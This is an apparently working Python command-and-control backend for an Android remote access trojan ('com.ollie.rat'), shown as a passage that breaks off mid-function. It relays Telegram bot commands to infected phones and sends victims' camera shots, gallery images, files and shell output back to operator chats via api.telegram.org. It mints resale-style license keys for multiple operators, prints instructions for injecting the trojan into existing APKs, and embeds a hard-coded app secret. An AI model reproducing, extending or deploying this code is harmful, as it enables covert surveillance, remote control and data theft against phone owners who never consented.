#!/usr/bin/env python3
"""Telegram relay + license-key backend for the com.ollie.rat payload.

Stdlib-only Python 3 HTTP service. Holds the Telegram bot token server-side;
APKs authenticate with HMAC-signed license keys (X-Rat-Key header) and
long-poll /api/poll, posting replies/files to /api/sendMessage and /api/sendFile.
The bot owner talks to the Telegram bot directly; the server routes commands to
devices and relays their answers back to the owner's chat.

Env:
  BOT_TOKEN        Telegram bot token (required)
  KEY_SECRET       HMAC secret for license keys (auto-generated + persisted if unset)
  OWNER_CHAT_ID    Numeric Telegram chat id allowed to control the bot (optional;
                   if unset, first /start from a private chat binds the owner)
  BIND_CODE        If set, owner binding requires /bind <code>
  PUBLIC_URL       Public base URL shown in /newkey help (defaults to RENDER_EXTERNAL_URL)
  PORT             HTTP port (default 8080)
  DATA_DIR         State directory (default ./data next to this file)
  STATE_CHAT_ID    Optional chat id for the pinned Telegram state backup
                   (defaults to OWNER_CHAT_ID when set)
"""

import base64
import hashlib
import hmac
import json
import mimetypes
import os
import re
import secrets
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
import zlib
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ANDROID_NS = ""
TG_API = "https://api.telegram.org"
MAX_UPLOAD = 49_000_000
MAX_JSON_BODY = 128 * 1024
MAX_TEXT_CHARS = 3900
MAX_CAPTION_CHARS = 1024
MAX_POLL_TIMEOUT = 50.0
MAX_QUEUE = 200
ONLINE_WINDOW_SECONDS = 45.0
KEY_ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"
# State backup lives in one pinned Telegram message in the owner's private
# chat (Render's free filesystem is ephemeral). Prefix keeps it recognizable.
STATE_MARKER = "RATSTATE1:"
STATE_MAX_MESSAGE = 4000

BOT_TOKEN = ""
OWNER_CHAT_ID = None
BIND_CODE = ""
KEY_SECRET = ""
PUBLIC_URL = ""
STATE = None

# Steroid-style client auth application identity. Overridable from env so
# Kanha can rotate credentials without touching code.
APP_NAME = "Mark"
APP_OWNER_ID = "own_b58721ae948e4f9a"
APP_SECRET = "sec_c02584b2be093dd3c8c02d2b96f166ee"
APP_VERSION = "1.0.0"
APP_ID = ""
SESSION_TTL_SECONDS = 3600

_sessions = {}
_sessions_lock = threading.RLock()


# --------------------------------------------------------------------------
# License keys: RAT-XXXX-XXXX-XXXX-XXXX (base32 of 4-byte id + 6-byte HMAC)
# --------------------------------------------------------------------------

def b32encode(data: bytes) -> str:
    bits = 0
    value = 0
    out = []
    for byte in data:
        value = (value << 8) | byte
        bits += 8
        while bits >= 5:
            bits -= 5
            out.append(KEY_ALPHABET[(value >> bits) & 31])
    if bits > 0:
        out.append(KEY_ALPHABET[(value << (5 - bits)) & 31])
    return "".join(out)


def b32decode(text: str):
    value = 0
    bits = 0
    out = bytearray()
    for char in text:
        idx = KEY_ALPHABET.find(char)
        if idx < 0:
            return None
        value = (value << 5) | idx
        bits += 5
        if bits >= 8:
            bits -= 8
            out.append((value >> bits) & 0xFF)
    return bytes(out)


def normalize_key(key: str) -> str:
    if not key:
        return ""
    raw = key.strip().upper()
    if raw.startswith("RAT-"):
        raw = raw[4:]
    return raw.replace("-", "").replace(" ", "")


def key_mac(key_id: bytes) -> bytes:
    return hmac.new(KEY_SECRET.encode("utf-8"), b"ratkey:" + key_id, hashlib.sha256).digest()[:6]


def make_key() -> str:
    key_id = secrets.token_bytes(4)
    raw = key_id + key_mac(key_id)
    text = b32encode(raw)
    return "RAT-" + "-".join(text[i:i + 4] for i in range(0, len(text), 4))


def verify_key(key: str):
    """Returns (key_id_hex, canonical_key) when valid and not revoked."""
    normalized = normalize_key(key)
    if len(normalized) != 16 or not KEY_SECRET:
        return None
    raw = b32decode(normalized)
    if raw is None or len(raw) != 10:
        return None
    key_id, mac = raw[:4], raw[4:]
    if not hmac.compare_digest(mac, key_mac(key_id)):
        return None
    kid = key_id.hex()
    with STATE.lock:
        if kid in STATE.revoked:
            return None
    canonical = "RAT-" + "-".join(normalized[i:i + 4] for i in range(0, 16, 4))
    return kid, canonical


def key_id_from_key(key: str):
    verified = verify_key(key)
    if verified:
        return verified[0]
    normalized = normalize_key(key)
    if len(normalized) == 16:
        raw = b32decode(normalized)
        if raw and len(raw) == 10:
            return raw[:4].hex()
    return None


# --------------------------------------------------------------------------
# Steroid-style client sessions (init -> license/activate -> session/check -> data)
# --------------------------------------------------------------------------

def clean_installation_id(value: str) -> str:
    return re.sub(r"[^A-Za-z0-9._:-]", "", value or "")[:128]


def app_credentials_match(name: str, owner_id: str, secret: str) -> bool:
    return (
        bool(APP_SECRET)
        and hmac.compare_digest(name, APP_NAME)
        and hmac.compare_digest(owner_id, APP_OWNER_ID)
        and hmac.compare_digest(secret, APP_SECRET)
    )


def create_session(kid: str, key: str, installation_id: str):
    token = "ses_" + secrets.token_urlsafe(24)
    now = time.time()
    expires = now + SESSION_TTL_SECONDS
    with _sessions_lock:
        # One live session per device key; re-activation rotates the token.
        for old_token in [t for t, s in _sessions.items() if s.get("kid") == kid]:
            _sessions.pop(old_token, None)
        _sessions[token] = {
            "kid": kid,
            "key": key,
            "installation_id": installation_id,
            "created": now,
            "expires": expires,
        }
    return token, int(expires)


def lookup_session(token: str):
    if not token:
        return None
    with _sessions_lock:
        session = _sessions.get(token)
        if not session:
            return None
        if time.time() > session["expires"]:
            _sessions.pop(token, None)
            return None
        kid = session["kid"]
        with STATE.lock:
            if kid in STATE.revoked:
                _sessions.pop(token, None)
                return None
        return dict(session)


def refresh_session(token: str, session: dict):
    now = time.time()
    expires = now + SESSION_TTL_SECONDS
    with _sessions_lock:
        current = _sessions.get(token)
        if current:
            current["expires"] = expires
    session["expires"] = expires
    return int(expires)


def drop_sessions_for(kid: str) -> None:
    with _sessions_lock:
        for token in [t for t, s in _sessions.items() if s.get("kid") == kid]:
            _sessions.pop(token, None)


def token_from_request(headers, payload=None) -> str:
    auth = (headers.get("Authorization") or "").strip()
    if auth.lower().startswith("bearer "):
        return auth[7:].strip()
    header_token = (headers.get("X-Session-Token") or "").strip()
    if header_token:
        return header_token
    if isinstance(payload, dict):
        for name in ("sessionToken", "session_token", "token"):
            value = payload.get(name)
            if isinstance(value, str) and value.strip():
                return value.strip()
    return ""


# --------------------------------------------------------------------------
# Persistent state + in-memory device registry
# --------------------------------------------------------------------------

class State:
    def __init__(self, data_dir: str, remote_chat_id=None):
        self.lock = threading.RLock()
        self.data_dir = data_dir
        try:
            os.makedirs(data_dir, exist_ok=True)
        except OSError:
            pass
        self.path = os.path.join(data_dir, "state.json")
        self.owner_chat_id = None
        self.tg_offset = 0
        self.keys = {}
        self.revoked = {}
        self.bindings = {}
        self.admins = {}
        self.remote_chat_id = remote_chat_id
        self._remote_message_id = None
        self._stale_pin_id = None
        self._last_remote_payload = ""
        self.load()

    def _apply(self, data: dict) -> None:
        owner = data.get("owner_chat_id")
        self.owner_chat_id = int(owner) if owner is not None else None
        keys = data.get("keys")
        self.keys = keys if isinstance(keys, dict) else {}
        revoked = data.get("revoked")
        self.revoked = revoked if isinstance(revoked, dict) else {}
        bindings = data.get("bindings")
        self.bindings = bindings if isinstance(bindings, dict) else {}
        admins = data.get("admins")
        self.admins = admins if isinstance(admins, dict) else {}

    def load(self) -> None:
        local = None
        try:
            with open(self.path, "r", encoding="utf-8") as handle:
                local = json.load(handle)
            if isinstance(local, dict):
                self._apply(local)
                self.tg_offset = int(local.get("tg_offset", 0))
        except (OSError, ValueError, TypeError):
            pass
        if self.remote_chat_id is None and self.owner_chat_id is not None:
            self.remote_chat_id = int(self.owner_chat_id)
        if self.remote_chat_id is not None:
            remote = self._fetch_remote()
            if remote is not None:
                self._apply(remote)
                self._last_remote_payload = self._encode_remote()
                print(f"[state] restored from Telegram pinned message ({len(self.keys)} keys, {len(self.admins)} admins)", flush=True)

    def _encode_remote(self) -> str:
        data = {
            "v": 1,
            "owner_chat_id": self.owner_chat_id,
            "keys": self.keys,
            "revoked": self.revoked,
            "bindings": self.bindings,
            "admins": self.admins,
        }
        raw = json.dumps(data, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
        return STATE_MARKER + base64.urlsafe_b64encode(zlib.compress(raw, 9)).decode("ascii")

    @staticmethod
    def _decode_remote(text: str):
        if not isinstance(text, str) or not text.startswith(STATE_MARKER):
            return None
        try:
            raw = base64.urlsafe_b64decode(text[len(STATE_MARKER):].encode("ascii"))
            data = json.loads(zlib.decompress(raw).decode("utf-8"))
            return data if isinstance(data, dict) else None
        except Exception:
            return None

    def _fetch_remote(self):
        if not BOT_TOKEN or self.remote_chat_id is None:
            return None
        try:
            chat = tg_api("getChat", {"chat_id": int(self.remote_chat_id)}, timeout=10.0)
        except Exception:
            return None
        if not chat.get("ok"):
            print(f"[state] pinned state fetch failed: {chat.get('description', 'error')}", flush=True)
            return None
        pinned = (chat.get("result") or {}).get("pinned_message") or {}
        text = pinned.get("text") or ""
        data = self._decode_remote(text)
        if data is not None:
            self._remote_message_id = pinned.get("message_id")
            return data
        if pinned and (pinned.get("from") or {}).get("is_bot"):
            self._stale_pin_id = pinned.get("message_id")
        return None

    def _push_remote(self, payload: str) -> bool:
        if not BOT_TOKEN or self.remote_chat_id is None:
            return False
        if len(payload) > STATE_MAX_MESSAGE:
            print(f"[state] remote backup too large ({len(payload)} chars); keeping local only", flush=True)
            return False
        chat_id = int(self.remote_chat_id)
        if self._remote_message_id is not None:
            res = tg_api("editMessageText", {
                "chat_id": chat_id,
                "message_id": self._remote_message_id,
                "text": payload,
                "disable_web_page_preview": True,
            }, timeout=10.0)
            if res.get("ok"):
                return True
            desc = str(res.get("description", ""))
            print(f"[state] editMessageText failed: {desc}", flush=True)
            if "not modified" in desc:
                return True
            if "not found" not in desc and "can't be edited" not in desc:
                return False
            self._remote_message_id = None
        sent = tg_api("sendMessage", {
            "chat_id": chat_id,
            "text": payload,
            "disable_notification": True,
            "disable_web_page_preview": True,
        }, timeout=10.0)
        if not sent.get("ok"):
            print(f"[state] sendMessage backup failed: {sent.get('description', 'error')}", flush=True)
            return False
        message_id = (sent.get("result") or {}).get("message_id")
        if message_id is None:
            return False
        pinned = tg_api("pinChatMessage", {
            "chat_id": chat_id,
            "message_id": message_id,
            "disable_notification": True,
        }, timeout=10.0)
        if not pinned.get("ok"):
            print(f"[state] pinChatMessage failed: {pinned.get('description', 'error')}", flush=True)
        self._remote_message_id = message_id
        if self._stale_pin_id and self._stale_pin_id != message_id:
            tg_api("unpinChatMessage", {"chat_id": chat_id, "message_id": self._stale_pin_id}, timeout=10.0)
            self._stale_pin_id = None
        return True

    def save(self) -> None:
        with self.lock:
            data = {
                "owner_chat_id": self.owner_chat_id,
                "tg_offset": self.tg_offset,
                "keys": self.keys,
                "revoked": self.revoked,
                "bindings": self.bindings,
                "admins": self.admins,
            }
            tmp = self.path + ".tmp"
            try:
                with open(tmp, "w", encoding="utf-8") as handle:
                    json.dump(data, handle, ensure_ascii=False, indent=1)
                os.replace(tmp, self.path)
            except OSError:
                pass
            payload = self._encode_remote()
            if payload != self._last_remote_payload:
                if self._push_remote(payload):
                    self._last_remote_payload = payload


class Device:
    def __init__(self, kid: str):
        self.kid = kid
        self.label = ""
        self.device = ""
        self.key = ""
        self.last_seen = 0.0
        self.cond = threading.Condition()
        self.queue = []


_devices = {}
_devices_lock = threading.RLock()
_update_lock = threading.Lock()
_last_update_id = 0
STARTED_AT = time.time()


def next_update_id() -> int:
    global _last_update_id
    with _update_lock:
        now = int(time.time() * 1000)
        _last_update_id = now if now > _last_update_id else _last_update_id + 1
        return _last_update_id


def get_device(kid: str) -> Device:
    with _devices_lock:
        dev = _devices.get(kid)
        if dev is None:
            dev = Device(kid)
            _devices[kid] = dev
        return dev


def touch_device(kid: str, key: str, label: str, device: str) -> Device:
    dev = get_device(kid)
    with dev.cond:
        if key:
            dev.key = key
        if label:
            dev.label = label
        if device:
            dev.device = device
        dev.last_seen = time.time()
    return dev


def list_devices():
    with _devices_lock:
        return list(_devices.values())


def enqueue_command(dev: Device, text: str) -> None:
    with dev.cond:
        dev.queue.append((next_update_id(), text))
        if len(dev.queue) > MAX_QUEUE:
            del dev.queue[:-MAX_QUEUE]
        dev.cond.notify_all()


def wait_commands(dev: Device, offset: int, timeout: float):
    deadline = time.time() + timeout
    with dev.cond:
        while True:
            dev.queue = [(uid, text) for (uid, text) in dev.queue if uid >= offset]
            if dev.queue:
                return list(dev.queue[:100])
            remaining = deadline - time.time()
            if remaining <= 0:
                return []
            dev.cond.wait(min(remaining, 1.0))


# --------------------------------------------------------------------------
# Telegram Bot API helpers
# --------------------------------------------------------------------------

def tg_api(method: str, payload=None, body: bytes = None, content_type: str = None, timeout: float = 45.0):
    url = f"{TG_API}/bot{BOT_TOKEN}/{method}"
    if body is None:
        body = json.dumps(payload if payload is not None else {}).encode("utf-8")
        content_type = "application/json; charset=utf-8"
    request = urllib.request.Request(url, data=body, headers={"Content-Type": content_type})
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return json.loads(response.read().decode("utf-8", "replace"))
    except urllib.error.HTTPError as error:
        raw = error.read().decode("utf-8", "replace")
        try:
            return json.loads(raw)
        except ValueError:
            return {"ok": False, "error_code": error.code, "description": raw[:300]}
    except Exception as error:  # network errors: report in Bot API shape
        return {"ok": False, "error_code": 502, "description": str(error)[:300]}


# Telegram Premium custom emoji (custom_emoji entities / icon_custom_emoji_id).
# Sending works when the bot owner has Telegram Premium; clients that cannot
# render custom emoji show the plain unicode fallback. IDs come from public
# custom emoji packs (TgAndroidIcons / vector_icons_by_fStikBot etc.).
PREMIUM_EMOJI = {
    "🔑": "6005570495603282482",
    "📱": "5985833664884250583",
    "📊": "5870921681735781843",
    "🆔": "5870994129244131212",
    "🪪": "5967548335542767952",
    "📖": "5877597667231534929",
    "🧾": "5877597667231534929",
    "❓": "5873121512445187130",
    "👑": "5807868868886009920",
    "⚙️": "5870982283724328568",
    "⚙": "5870982283724328568",
    "⚡️": "5843553939672274145",
    "⚡": "5843553939672274145",
    "📍": "6042011682497106307",
    "🔐": "6037249452824072506",
    "🔒": "6037249452824072506",
    "🔓": "6037496202990194718",
    "📷": "5778335621491723621",
    "🖼": "6035128606563241721",
    "📄": "5870528606328852614",
    "📁": "5870528606328852614",
    "📂": "5870528606328852614",
    "💻": "5282843764451195532",
    "🖥": "5282843764451195532",
    "🏠": "5873147866364514353",
    "🔄": "5258420634785947640",
    "🔀": "5258420634785947640",
    "🎉": "6041731551845159060",
    "⏱": "5983150113483134607",
    "⏰": "5983150113483134607",
    "⏳": "5451732530048802485",
    "🌐": "5399898266265475100",
    "🧩": "5778672437122045013",
    "🛰": "5282843764451195532",
    "📡": "5988023995125993550",
    "🛠": "5988023995125993550",
    "⛔️": "5339233635620899144",
    "⛔": "5339233635620899144",
    "🚫": "5339233635620899144",
    "✅": "5870633910337015697",
    "🟢": "5870633910337015697",
    "❌": "5870657884844462243",
    "⚪️": "5229113891081956317",
    "⚪": "5229113891081956317",
    "👥": "5870772616305839506",
    "👤": "5870994129244131212",
    "🛡": "5926783847453692661",
    "🔍": "5258274739041883702",
    "💎": "5807465992363710697",
    "🔥": "6008118472066732010",
    "⭐️": "5874948844935974490",
    "⭐": "5874948844935974490",
    "🚀": "5445284980978621387",
    "🎯": "5350460637182993292",
    "💬": "5793933761594789855",
    "📬": "5985817223749439505",
    "📭": "5985817223749439505",
    "✉️": "5985817223749439505",
    "✍️": "5870753782874246579",
    "📝": "5870753782874246579",
    "📦": "5884479287171485878",
    "☕️": "5870764288364252592",
    "☕": "5870764288364252592",
    "🤖": "6030400221232501136",
    "💉": "5988023995125993550",
    "🎛": "5870982283724328568",
    "➕": "5775937998948404844",
    "➖": "5229113891081956317",
    "👁": "6037397706505195857",
    "💡": "5258216851472654189",
    "🧠": "5314413943035278948",
    "🔔": "6039486778597970865",
    "🎁": "6032644646587338669",
    "📌": "5397782960512444700",
    "💾": "5884448719889240368",
    "🔗": "5769289093221454192",
    "📎": "6039451237743595514",
    "🗑": "5870875489362513438",
    "🖋": "5870676941614354370",
    "🎨": "5814690801665446789",
    "ℹ️": "6028435952299413210",
    "ℹ": "6028435952299413210",
}
_PREMIUM_KEYS = sorted(PREMIUM_EMOJI, key=len, reverse=True)


def premium_entities(text: str):
    """Build custom_emoji entities (UTF-16 offsets) for known emoji in text."""
    entities = []
    if not text:
        return entities
    index = 0
    offset = 0
    length = len(text)
    while index < length:
        hit = None
        for key in _PREMIUM_KEYS:
            if text.startswith(key, index):
                hit = key
                break
        if hit is not None:
            units = len(hit.encode("utf-16-le")) // 2
            entities.append({
                "type": "custom_emoji",
                "offset": offset,
                "length": units,
                "custom_emoji_id": PREMIUM_EMOJI[hit],
            })
            offset += units
            index += len(hit)
        else:
            offset += 2 if ord(text[index]) > 0xFFFF else 1
            index += 1
    return entities


def premium_button(text: str, callback_data: str, emoji_key: str, style: str = None) -> dict:
    button = {"text": text, "callback_data": callback_data}
    emoji_id = PREMIUM_EMOJI.get(emoji_key)
    if emoji_id:
        button["icon_custom_emoji_id"] = emoji_id
    if style:
        button["style"] = style
    return button


def premium_kbutton(text: str, emoji_key: str = None, style: str = None) -> dict:
    button = {"text": text}
    emoji_id = PREMIUM_EMOJI.get(emoji_key) if emoji_key else None
    if emoji_id:
        button["icon_custom_emoji_id"] = emoji_id
    if style:
        button["style"] = style
    return button


def tg_send_message(chat_id: int, text: str, retries: int = 3, reply_markup=None) -> dict:
    if not text:
        text = "(empty)"
    cut = text[:MAX_TEXT_CHARS]
    entities = premium_entities(cut)
    last = {"ok": False, "description": "not sent"}
    for attempt in range(retries):
        payload = {
            "chat_id": chat_id,
            "text": cut,
            "disable_web_page_preview": True,
        }
        if entities:
            payload["entities"] = entities
        if reply_markup is not None:
            payload["reply_markup"] = reply_markup
        last = tg_api("sendMessage", payload)
        if not last.get("ok") and last.get("error_code") == 400 and entities:
            # Fallback: never lose the message if a custom emoji is rejected.
            payload.pop("entities", None)
            last = tg_api("sendMessage", payload)
        if last.get("ok"):
            return last
        code = last.get("error_code", 0)
        if code == 429:
            wait = (last.get("parameters") or {}).get("retry_after", 2)
            time.sleep(min(30, max(1, int(wait))))
        elif code >= 500 or code == 502:
            time.sleep(1.5 * (attempt + 1))
        else:
            break
    return last


def tg_edit_message(chat_id: int, message_id, text: str, reply_markup=None) -> dict:
    if not message_id:
        return tg_send_message(chat_id, text, reply_markup=reply_markup)
    cut = text[:MAX_TEXT_CHARS]
    entities = premium_entities(cut)
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "text": cut,
        "disable_web_page_preview": True,
    }
    if entities:
        payload["entities"] = entities
    if reply_markup is not None:
        payload["reply_markup"] = reply_markup
    result = tg_api("editMessageText", payload)
    if not result.get("ok") and result.get("error_code") == 400 and entities:
        payload.pop("entities", None)
        result = tg_api("editMessageText", payload)
    if not result.get("ok") and "not modified" in str(result.get("description", "")).lower():
        return {"ok": True}
    return result


def tg_answer_callback(callback_id: str, text: str = "", show_alert: bool = False) -> dict:
    return tg_api("answerCallbackQuery", {
        "callback_query_id": callback_id,
        "text": (text or "")[:200],
        "show_alert": bool(show_alert),
    }, timeout=15.0)


def sanitize_filename(name: str) -> str:
    if not name:
        return "file.bin"
    cleaned = re.sub(r'[^A-Za-z0-9._-]', "_", name)[:120].strip("._")
    return cleaned or "file.bin"


def tg_send_file(chat_id: int, filename: str, mime: str, data: bytes, caption: str, as_photo: bool) -> dict:
    method = "sendPhoto" if as_photo else "sendDocument"
    field = "photo" if as_photo else "document"
    boundary = "----RatRelay" + secrets.token_hex(12)
    safe_name = sanitize_filename(filename)

    parts = []

    def add_field(name: str, value: str) -> None:
        parts.append((
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{name}"\r\n\r\n'
            f"{value}\r\n"
        ).encode("utf-8"))

    add_field("chat_id", str(chat_id))
    if caption:
        add_field("caption", caption[:MAX_CAPTION_CHARS])
    parts.append((
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="{field}"; filename="{safe_name}"\r\n'
        f"Content-Type: {mime}\r\n\r\n"
    ).encode("utf-8"))
    parts.append(data)
    parts.append(f"\r\n--{boundary}--\r\n".encode("utf-8"))
    body = b"".join(parts)
    return tg_api(method, body=body, content_type=f"multipart/form-data; boundary={boundary}", timeout=180.0)


# --------------------------------------------------------------------------
# Owner chat commands
# --------------------------------------------------------------------------

HELP_TEXT = (
    "⚡️ MARK RAT RELAY — CONTROL PANEL ⚡️\n"
    "━━━━━━━━━━━━━━━━━━━━━━━\n"
    "🔑 /newkey <label> — mint a RAT-... license key (data goes to you)\n"
    "📱 /ls — keys & devices with online state\n"
    "🧾 /code <key|id|label> — resend client + inject code for a key\n"
    "🔓 /unbind <key|id|label> — clear the HWID/installation binding\n"
    "⛔️ /revoke <key|id|label> — block a key\n"
    "📖 /info — full guide: API, code snippets, hosting, commands\n"
    "🆔 /myid — show your chat id and role\n"
    "📊 /status — uptime, URL, online devices\n"
    "❓ /help — this menu\n"
    "🏠 /menu — tap-button control panel\n"
    "\n"
    "👑 OWNER ONLY\n"
    "➕ /addadmin <chat_id> [name]\n"
    "➖ /deladmin <chat_id>\n"
    "👥 /admins\n"
    "🔀 /assign <key|id|label> <chat_id>\n"
    "\n"
    "☕️ Client SDK: SteroidAuthClient.connect(key) then client.send(\"data\").\n"
    "📡 Device commands — tap a device in /ls, or send plain:\n"
    "   /ping /info /grant /cam [front|back] /gallery [n] [offset]\n"
    "   /pdf [n] [offset] /get <path> /shell <cmd> /help\n"
    "🎯 Target one device by prefixing its 4+ char key id:\n"
    "   ab12cd34: /cam front\n"
    "📬 Replies from each device arrive prefixed with its label."
)


def split_text(text: str, limit: int = MAX_TEXT_CHARS):
    chunks = []
    current = ""
    for raw_line in str(text).split("\n"):
        line = raw_line
        while len(line) > limit:
            if current:
                chunks.append(current)
                current = ""
            chunks.append(line[:limit])
            line = line[limit:]
        candidate = line if not current else current + "\n" + line
        if len(candidate) > limit:
            chunks.append(current)
            current = line
        else:
            current = candidate
    if current or not chunks:
        chunks.append(current)
    return chunks


def send_long(chat_id: int, text: str, reply_markup=None) -> bool:
    chunks = split_text(text)
    ok = True
    for index, chunk in enumerate(chunks):
        markup = reply_markup if index == len(chunks) - 1 else None
        result = tg_send_message(chat_id, chunk, reply_markup=markup)
        ok = ok and bool(result.get("ok"))
    return ok


def sanitize_label(value: str, fallback: str = "device") -> str:
    clean = re.sub(r"[\r\n]+", " ", value or "").strip()
    clean = re.sub(r"\s{2,}", " ", clean)[:32].strip()
    return clean or fallback


def is_owner_chat(chat_id) -> bool:
    with STATE.lock:
        return STATE.owner_chat_id is not None and int(chat_id) == STATE.owner_chat_id


def is_admin_chat(chat_id) -> bool:
    with STATE.lock:
        if STATE.owner_chat_id is not None and int(chat_id) == STATE.owner_chat_id:
            return True
        return str(chat_id) in STATE.admins


def key_owner_chat(kid: str):
    with STATE.lock:
        info = STATE.keys.get(kid)
        if isinstance(info, dict):
            owner = info.get("owner")
            if owner is not None:
                try:
                    return int(owner)
                except (TypeError, ValueError):
                    pass
        return STATE.owner_chat_id


def can_manage_key(chat_id, kid: str) -> bool:
    if is_owner_chat(chat_id):
        return True
    return key_owner_chat(kid) == int(chat_id)


def admin_display(chat_id) -> str:
    chat_id = int(chat_id)
    with STATE.lock:
        if STATE.owner_chat_id == chat_id:
            return "owner"
        info = STATE.admins.get(str(chat_id))
        if isinstance(info, dict):
            return str(info.get("label") or "admin")
    return "unknown"


def resolve_key_kid(arg: str):
    arg = (arg or "").strip()
    if not arg:
        return None
    kid = key_id_from_key(arg)
    if kid:
        return kid
    lowered = arg.lower()
    with STATE.lock:
        for kid, info in STATE.keys.items():
            if kid.startswith(lowered) or str(info.get("label", "")).lower() == lowered:
                return kid
    with _devices_lock:
        for kid, dev in _devices.items():
            if kid.startswith(lowered) or (dev.label.lower() == lowered):
                return kid
    return None


def known_kids():
    kids = set()
    with _devices_lock:
        kids.update(_devices.keys())
    with STATE.lock:
        kids.update(STATE.keys.keys())
        kids.difference_update(STATE.revoked.keys())
    return sorted(kids)


def integration_lines(kid: str, key: str, label: str):
    url = PUBLIC_URL or "(PUBLIC_URL not set)"
    lines = [
        f"key: {key}",
        f"label: {label}",
        f"id: {kid}",
        f"owner: {admin_display(key_owner_chat(kid))} ({key_owner_chat(kid)})",
        f"relay: {url}",
        "",
        "Java client (SteroidAuthClient, background thread):",
        f'new SteroidAuthClient("{APP_NAME}", "{APP_OWNER_ID}", "{APP_SECRET}", "{APP_VERSION}", "{url}")',
        f'    .setLabel("{label}")',
        f'    .connect("{key}");',
        'then client.send("data"), client.sendFile(file, "caption", true), client.poll(25)',
        "client source: client/src/com/ollie/rat/SteroidAuthClient.java",
        "client dex   : dist/SteroidAuthClient.dex",
        "",
        "Inject existing APK (Windows):",
        f'.\\inject.ps1 -HostApk <apk> -RelayUrl "{url}" -LicenseKey "{key}" -DeviceLabel "{label}"',
        "Inject (Linux/macOS/Termux):",
        f'sh inject.sh --host host.apk --relay "{url}" --key "{key}" --label "{label}"',
        "",
        f"Re-print this block any time: /code {kid}",
        "Device commands go here to the key owner's chat; /ls, /unbind, /revoke work too.",
    ]
    return lines


def guide_text(chat_id: int) -> str:
    is_owner = is_owner_chat(chat_id)
    role = "owner" if is_owner else ("admin" if is_admin_chat(chat_id) else "guest")
    url = PUBLIC_URL or "(PUBLIC_URL not set)"
    lines = [
        "⚡️ MARK RAT RELAY — FULL GUIDE ⚡️",
        f"🪪 role: {role} ({admin_display(chat_id)}) | chat id: {chat_id}",
        f"🤖 bot: @ratrp_bot | 🌐 relay: {url}",
        f"🧩 app: {APP_NAME} / {APP_ID} | ⏳ session TTL: {SESSION_TTL_SECONDS // 60} min",
        "",
        "🔐 HOW ACCESS WORKS",
        "1. Any new user messages the bot and gets their numeric chat id.",
        "2. Owner runs /addadmin <chat_id> <name> to make them admin.",
        "3. An admin runs /newkey <label>, gets a RAT-... key + client/inject code.",
        "4. That admin integrates the key into an APK (SteroidAuthClient or inject.ps1).",
        "5. Everything the APK/client sends arrives in the key owner's chat as [label] ...",
        "6. Owner sees/manages all keys; admin only sees/controls own keys.",
        "",
        "🎛 COMMANDS (everyone authorized)",
        "/newkey <label> - mint key owned by you + full code block",
        "/ls - keys/devices with online state, HWID, owner (owner sees all)",
        "/code <key|id|label> - resend code block for a key",
        "/unbind <key|id|label> - clear installation/HWID binding",
        "/revoke <key|id|label> - block key and drop its sessions",
        "/info - this guide | /myid - chat id/role | /status - server state",
        "/help - short menu",
    ]
    if is_owner:
        lines += [
            "",
            "👑 OWNER ONLY",
            "/addadmin <chat_id> [name] - authorize an admin",
            "/deladmin <chat_id> - remove admin (their keys move back to you)",
            "/admins - list owner + admins with key counts",
            "/assign <key|id|label> <chat_id> - move a key (and its data) to an admin",
        ]
    lines += [
        "",
        "☕️ CLIENT JAVA (SteroidAuthClient; needs INTERNET; call off main thread)",
        f'new SteroidAuthClient("{APP_NAME}", "{APP_OWNER_ID}", "{APP_SECRET}", "{APP_VERSION}", "{url}")',
        '    .setLabel("myapp")',
        '    .connect("RAT-XXXX-XXXX-XXXX-XXXX");',
        'auth.send("apk online: " + Build.MODEL);',
        'auth.sendFile(new File("/sdcard/DCIM/Camera/shot.jpg"), "latest shot", true);',
        'for (String cmd : auth.poll(25)) { /* owner command */ }',
        "Gotchas: client.connect() blocks - use a Thread; one installation per key",
        "(403 INSTALLATION_MISMATCH -> /unbind); heartbeat auto-renews every 30s.",
        "Build client dex: powershell -File .\\build.ps1 -ClientOnly",
        "",
        "🌐 CLIENT HTTP API (/api/v1/client/...)",
        "POST init {name,ownerId,secret,version} -> applicationId",
        "POST license/activate {licenseKey,installationId?,label?,deviceName?} -> sessionToken",
        "POST session/check {} + Authorization: Bearer <token>",
        "POST data {text|data} + Bearer -> Telegram text to key owner",
        "POST file multipart file,caption,photo=1 + Bearer -> Telegram photo/document",
        "GET  poll?offset=&timeout= + Bearer -> {updates:[{update_id,text}]}",
        "Legacy payload routes: /api/poll, /api/sendMessage, /api/sendFile + X-Rat-Key.",
        "",
        "💉 INJECT EXISTING APK",
        f'powershell -File .\\inject.ps1 -HostApk <apk> -RelayUrl "{url}" -LicenseKey "<key>" -DeviceLabel "<label>"',
        f'sh inject.sh --host host.apk --relay "{url}" --key "<key>" --label "<label>"',
        "Payload: root-only Android RAT (com.ollie.rat), Telegram controlled.",
        "",
        "📡 DEVICE COMMANDS (tap a device in /ls, or send plain; prefix id e.g. ab12cd34: /cam front)",
        "/ping /info /grant /cam [back|front] /gallery [count] [offset]",
        "/pdf [count] [offset] /get <absolute path> /shell <cmd> /help /start",
        "Owner broadcast hits all devices; admin broadcast hits own devices only.",
        "",
        "🛰 HOSTING / KEEPING ALIVE",
        "- Live relay: Render web service mark-relay (python app.py).",
        "- Self-ping every 5 min to <PUBLIC_URL>/healthz keeps the free instance awake.",
        "- GitHub Actions keepawake.yml + keepalive.yml also curl /healthz every 5 min.",
        "- GET and HEAD /healthz both return 200 for UptimeRobot / external monitors.",
        "- Only ONE Telegram poller per bot token: never run a local relay alongside Render.",
        "- Keys are stateless HMAC; admins/bindings/state pinned to Telegram survive restarts.",
        "- /newkey and /info always print the current PUBLIC_URL.",
    ]
    return "\n".join(lines)


def resolve_device_arg(arg: str):
    arg = (arg or "").strip()
    if not arg:
        return None
    canonical = key_id_from_key(arg)
    if canonical:
        dev = get_device(canonical)
        return dev
    lowered = arg.lower()
    with _devices_lock:
        for dev in _devices.values():
            if dev.kid.startswith(lowered):
                return dev
            if dev.label.lower() == lowered:
                return dev
    with STATE.lock:
        for kid, info in STATE.keys.items():
            if kid.startswith(lowered) or (info.get("label", "").lower() == lowered):
                dev = get_device(kid)
                if not dev.key:
